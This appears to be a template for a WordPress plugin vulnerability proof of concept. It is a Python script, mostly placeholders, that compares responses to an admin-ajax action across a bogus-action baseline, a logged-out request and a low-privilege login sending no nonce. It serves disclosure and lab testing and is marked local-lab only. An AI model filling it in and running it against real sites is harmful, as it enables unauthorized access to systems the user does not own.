#!/usr/bin/env python
"""<Plugin Name> <= <version>
<One-line vulnerability summary, e.g. "Subscriber+ Missing Authorization on wp_ajax_foo">.

  Endpoint    : POST /wp-admin/admin-ajax.php   action=<action>
  CWE         : CWE-### <name>  (+ CWE-352 CSRF - no nonce either)
  Access      : <Unauthenticated | Authenticated - Subscriber is enough | Contributor+>
  Precondition: <none, or the exact configuration required - and say whether it is the default>
  CVSS 3.1    : <score>  AV:?/AC:?/PR:?/UI:?/S:?/C:?/I:?/A:?
                <floor note, if the score depends on a judgement call>

<Two or three paragraphs of root cause: which file:line registers the entry point, what
guard is missing, and which sibling handler in the same release DOES check - that contrast
is what makes it an omission rather than a design choice.>

HOW THIS SCRIPT JUDGES
  The boundary is proven by the DIFFERENCE between actors, not by any single response
  (protocol E-2):
      baseline / logged out  -> HTTP 400, body "0"
      <attacker role>        -> <the exact expected response>
  Where possible it also checks PERSISTED STATE, because a 200 alone is not proof.

<Anything measured that bounds the impact DOWNWARD goes here too - e.g. "no PHP code
injection, the value is written with var_export()". Writing the limits down is how the
report stays honest.>

LOCAL LAB ONLY.  Never run this against a site you do not own.
"""
import argparse
import sys

import requests

sys.stdout.reconfigure(encoding="utf-8", errors="replace")

AJAX = "/wp-admin/admin-ajax.php"
ACTION = "<action>"


def step_baseline(base: str) -> bool:
    """A non-existent action gives WordPress's standard refusal, so the difference below is
    the finding and not just 'admin-ajax answers everything'."""
    r = requests.post(base + AJAX, data={"action": "rt_bogus_action_zz"}, timeout=60)
    ok = r.status_code == 400
    print(f"[1] baseline, bogus action  -> HTTP {r.status_code} body={r.text.strip()[:40]!r}")
    print("    " + ("[+] standard refusal" if ok else "[!] unexpected baseline; results below are not comparable"))
    return ok


def step_unauth(base: str) -> bool:
    """For an AUTHENTICATED finding this proves the action is not nopriv, which isolates the
    defect to the missing capability check.  For an UNAUTHENTICATED finding, this IS the attack."""
    r = requests.post(base + AJAX, data={"action": ACTION}, timeout=60)
    print(f"[2] no session at all       -> HTTP {r.status_code} body={r.text.strip()[:60]!r}")
    return r.status_code == 400


def login(base: str, user: str, password: str, label: str) -> requests.Session:
    s = requests.Session()
    s.post(
        base + "/wp-login.php",
        data={"log": user, "pwd": password, "wp-submit": "Log In", "testcookie": "1"},
        cookies={"wordpress_test_cookie": "WP Cookie check"},
        timeout=60,
        allow_redirects=True,
    )
    if not any(c.name.startswith("wordpress_logged_in_") for c in s.cookies):
        sys.exit(f"[!] could not log in as {user!r} - check the credentials")
    print(f"[3] logged in as {label} {user!r}")
    return s


def step_attack(base: str, s: requests.Session) -> bool:
    # NOTE: no nonce field of any kind is sent.
    r = s.post(base + AJAX, data={"action": ACTION}, timeout=60)
    text = r.text.strip()
    ok = r.status_code == 200 and "<expected marker>" in text
    print(f"[4] <ROLE> attack           -> HTTP {r.status_code} body={text[:120]!r}")
    print("    " + ("[+] authorization boundary crossed" if ok else "[-] refused; check the preconditions"))
    return ok


def main() -> None:
    ap = argparse.ArgumentParser(description="<Plugin> <= <version> <vuln summary>")
    ap.add_argument("--url", default="http://localhost:8080", help="target base URL (LOCAL LAB ONLY)")
    ap.add_argument("--user", default="<login>", help="attacker username")
    ap.add_argument("--password", default="<password>", help="attacker password")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    print(f"target: {base}  (local lab only)\n")
    baseline_ok = step_baseline(base)
    refused = step_unauth(base)
    session = login(base, args.user, args.password, "<ROLE>")
    crossed = step_attack(base, session)

    print()
    print("Judge by persisted state, not by the response (protocol E-2):")
    print("    <wp option get ... / wp post list ... / grep ...>")
    print("    # <before> -> <after>")
    print()
    if baseline_ok and refused and crossed:
        print("RESULT: VULNERABLE - <one sentence, at the issue's real size>.")
        sys.exit(0)
    print("RESULT: not reproduced - <what to check first>.")
    sys.exit(1)


if __name__ == "__main__":
    main()
